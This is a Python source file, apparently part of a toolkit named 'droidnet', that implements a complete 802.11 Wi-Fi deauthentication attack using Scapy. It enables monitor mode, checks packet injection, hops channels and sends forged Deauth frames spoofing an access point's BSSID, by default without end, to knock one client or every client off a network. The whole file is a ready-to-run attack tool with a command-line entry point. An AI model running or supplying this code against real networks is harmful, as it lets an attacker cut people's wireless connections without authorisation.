"""
802.11 Deauthentication Module.

Sends forged Deauth frames (type 0xC0) to a specific client or to all
clients on an AP (broadcast), forcing WiFi disconnection.

Android limitation:
    Most integrated Android WiFi chips do NOT support monitor mode or
    packet injection. Recommended alternatives:
        · Alfa AWUS036ACH via OTG
        · Run from Raspberry Pi or Kali PC
        · ESP8266 with Deauther firmware (standalone)

WPA3 note:
    WPA3 implements Management Frame Protection (MFP/802.11w). This
    attack does NOT work against WPA3 networks with MFP active.

Requires:
    pip install scapy
"""

import re
import subprocess
import sys
import threading
import time

from rich import print as rprint

from droidnet.core.guard import terminating_signals
from droidnet.core.logger import get_logger
from droidnet.core.markup import esc
from droidnet.platform.utils import check_root, resolve_command

log = get_logger(__name__)

# Non-overlapping 2.4 GHz channels (the most used). For a full hop
# add 2-13, but it slows down effective injection significantly.
_DEFAULT_HOP_CHANNELS = (1, 6, 11)
_DEFAULT_HOP_INTERVAL = 0.5  # seconds per channel

# Scapy may be unavailable on Android — handle gracefully at import time
try:
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp
    _SCAPY_OK = True
except (ImportError, OSError):
    _SCAPY_OK = False

BROADCAST = "ff:ff:ff:ff:ff:ff"

_MAC_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")
_IFACE_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,14}$")


def _valid_mac(mac: str) -> bool:
    """True if *mac* is a well-formed colon-separated 48-bit MAC address."""
    return bool(_MAC_RE.match(mac))


def _valid_iface(iface: str) -> bool:
    """True if *iface* is a safe Linux network interface name (no path/flag chars)."""
    return isinstance(iface, str) and bool(_IFACE_RE.fullmatch(iface))


def _check_monitor_mode(iface: str) -> bool:
    """
    Return True if *iface* is in monitor mode.

    Reads /sys/class/net/<iface>/type (803 = IEEE 802.11 monitor).
    More reliable than parsing iwconfig text output.
    """
    if not _valid_iface(iface):
        return False
    try:
        with open(f"/sys/class/net/{iface}/type") as fh:
            return fh.read().strip() == "803"
    except Exception:
        return False


def _enable_monitor(iface: str) -> bool:
    """
    Attempt to put *iface* into monitor mode using ip + iw.

    Returns True if successful, False if the chip does not support it.
    """
    rprint(f"[yellow][!][/yellow] Attempting to activate monitor mode on {esc(iface)}...")
    iw = resolve_command("iw") or "iw"
    try:
        subprocess.run(["ip", "link", "set", iface, "down"], capture_output=True, timeout=10, check=True)
        subprocess.run([iw, "dev", iface, "set", "type", "monitor"], capture_output=True, timeout=10, check=True)
        subprocess.run(["ip", "link", "set", iface, "up"], capture_output=True, timeout=10, check=True)
    except (OSError, subprocess.SubprocessError) as exc:
        log.warning("monitor mode enable failed iface=%s: %s", iface, exc)
        return False
    time.sleep(1)
    return _check_monitor_mode(iface)


def _disable_monitor(iface: str) -> None:
    """Restore *iface* to managed mode. Best-effort, swallows errors."""
    rprint(f"[dim][·] Restoring {esc(iface)} to managed mode...[/dim]")
    iw = resolve_command("iw") or "iw"
    for cmd in (["ip", "link", "set", iface, "down"],
                [iw, "dev", iface, "set", "type", "managed"],
                ["ip", "link", "set", iface, "up"]):
        try:
            subprocess.run(cmd, capture_output=True, timeout=10, check=True)
        except (OSError, subprocess.SubprocessError) as exc:
            log.warning("monitor mode restore failed iface=%s cmd=%s: %s", iface, cmd, exc)
            rprint(f"[yellow]Interface restoration step failed: {esc(exc)}[/yellow]")


def _injection_supported(iface: str) -> bool | None:
    """
    Verifies if the chipset injects 802.11 packets.

    Strategy:
        1. If aireplay-ng is in PATH → `aireplay-ng --test <iface>` and
           look for "Injection is working" in the output.
        2. If not found → returns None (we cannot check it, do not
           block the user).
    """
    aireplay = resolve_command("aireplay-ng")
    if not aireplay:
        return None
    try:
        proc = subprocess.run(
            [aireplay, "--test", iface],
            capture_output=True, text=True, timeout=12,
        )
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError):
        return None
    output = (proc.stdout or "") + (proc.stderr or "")
    return "Injection is working" in output


def _set_channel(iface: str, channel: int) -> bool:
    """`iw dev <iface> set channel <ch>`. True if retcode == 0."""
    iw = resolve_command("iw") or "iw"
    try:
        proc = subprocess.run(
            [iw, "dev", iface, "set", "channel", str(channel)],
            capture_output=True, timeout=2,
        )
    except (OSError, subprocess.SubprocessError):
        return False
    return proc.returncode == 0


class _ChannelHopper:
    """
    Background thread that rotates the channel of the interface in monitor mode.

    Useful when the AP channel is unknown or when attacking multiple APs
    (broadcast). Stop by calling stop().
    """
    def __init__(
        self,
        iface: str,
        channels: tuple[int, ...] = _DEFAULT_HOP_CHANNELS,
        interval: float = _DEFAULT_HOP_INTERVAL,
    ) -> None:
        self.iface    = iface
        self.channels = channels
        self.interval = interval
        self._stop    = threading.Event()
        self._thread: threading.Thread | None = None

    def start(self) -> None:
        if self._thread:
            return
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join()

    def _loop(self) -> None:
        i = 0
        while not self._stop.is_set():
            _set_channel(self.iface, self.channels[i % len(self.channels)])
            i += 1
            self._stop.wait(self.interval)


def _build_deauth(target_mac: str, bssid: str, reason: int = 7):
    """
    Build the 802.11 Deauth Scapy frame.

    Frame structure:
        RadioTap / Dot11(addr1=target, addr2=bssid, addr3=bssid) / Dot11Deauth(reason)

    reason=7 ("Class 3 frame from unassociated STA") is the most
    common code used by legitimate APs and audit tools.
    """
    return (
        RadioTap() /
        Dot11(addr1=target_mac, addr2=bssid, addr3=bssid) /
        Dot11Deauth(reason=reason)
    )


def deauth_target(
    target_mac: str,
    bssid: str,
    iface: str,
    count: int = 0,
    interval: float = 0.1,
    channel: int | None = None,
) -> None:
    """
    Orchestrate the full deauthentication attack.

    Args:
        target_mac : Client MAC to disconnect, or BROADCAST for all clients.
        bssid      : AP BSSID (used as the spoofed frame source).
        iface      : Interface in monitor mode (e.g. wlan0mon).
        count      : Frames to send; 0 = infinite until Ctrl+C.
        interval   : Seconds between frames (default 0.1 s = 10 fps).
        channel    : 802.11 channel of the AP. If None, channel hopping is
                     performed in bg over 1/6/11.
    """
    if not _SCAPY_OK:
        log.warning("deauth aborted: scapy unavailable")
        rprint("[red][✗] Scapy unavailable. Check installation and socket permissions.[/red]")
        return

    if not check_root():
        log.warning("deauth refused: root required")
        rprint("[red][✗] Root required.[/red]")
        return

    if not _valid_mac(bssid):
        log.warning("deauth rejected: invalid BSSID %r", bssid)
        rprint(f"[red][✗] Invalid BSSID: {esc(bssid)}[/red]")
        return
    if target_mac != BROADCAST and not _valid_mac(target_mac):
        log.warning("deauth rejected: invalid target MAC %r", target_mac)
        rprint(f"[red][✗] Invalid target MAC: {esc(target_mac)}[/red]")
        return
    if not _valid_iface(iface):
        log.warning("deauth rejected: invalid interface %r", iface)
        rprint(f"[red][✗] Invalid interface: {esc(iface)}[/red]")
        return

    if count < 0 or interval < 0 or (channel is not None and channel <= 0):
        raise ValueError("count/interval must be non-negative and channel positive")
    we_enabled_monitor = False
    hopper: _ChannelHopper | None = None
    sent = 0
    started = False
    with terminating_signals():
        try:
            if not _check_monitor_mode(iface):
                # Restoration is required even if enabling fails halfway through.
                we_enabled_monitor = True
                if not _enable_monitor(iface):
                    log.warning("deauth aborted: could not enable monitor mode iface=%s", iface)
                    rprint(f"[red]Could not enable monitor mode on {esc(iface)}.[/red]")
                    return
            if _injection_supported(iface) is False:
                log.warning("deauth aborted: injection test failed iface=%s", iface)
                rprint("[red]Injection test failed.[/red]")
                return
            if channel is not None:
                if not _set_channel(iface, channel):
                    log.warning("deauth aborted: could not set channel=%d iface=%s", channel, iface)
                    rprint(f"[yellow]Could not set channel {channel}; stopping.[/yellow]")
                    return
            else:
                hopper = _ChannelHopper(iface)
                hopper.start()
            frame = _build_deauth(target_mac, bssid)
            started = True
            log.info(
                "deauth started target=%s bssid=%s iface=%s count=%d channel=%s",
                target_mac, bssid, iface, count,
                channel if channel is not None else "hop",
            )
            rprint(f"[bold red]Deauth started on {esc(iface)}. Ctrl+C to stop.[/bold red]")
            while count == 0 or sent < count:
                # sendp(inter=) only spaces packets within a single call, so pace
                # the per-frame sends here instead.
                sendp(frame, iface=iface, verbose=False)
                sent += 1
                rprint(f"  [dim][→] Frames sent: {sent}[/dim]", end="\r")
                time.sleep(interval)
        except KeyboardInterrupt:
            rprint(f"\n[bold yellow][!][/bold yellow] Stopped. {sent} frames total.")
        finally:
            try:
                if hopper:
                    hopper.stop()
            finally:
                if we_enabled_monitor:
                    _disable_monitor(iface)
                if started:
                    log.info(
                        "deauth stopped target=%s bssid=%s iface=%s sent=%d",
                        target_mac, bssid, iface, sent,
                    )


if __name__ == "__main__":
    if len(sys.argv) < 4:
        rprint("[yellow]Usage: python -m droidnet.modules.deauther <MAC|broadcast> <BSSID> <IFACE>[/yellow]")
        sys.exit(1)

    _target = BROADCAST if sys.argv[1].lower() == "broadcast" else sys.argv[1]
    deauth_target(_target, sys.argv[2], sys.argv[3])
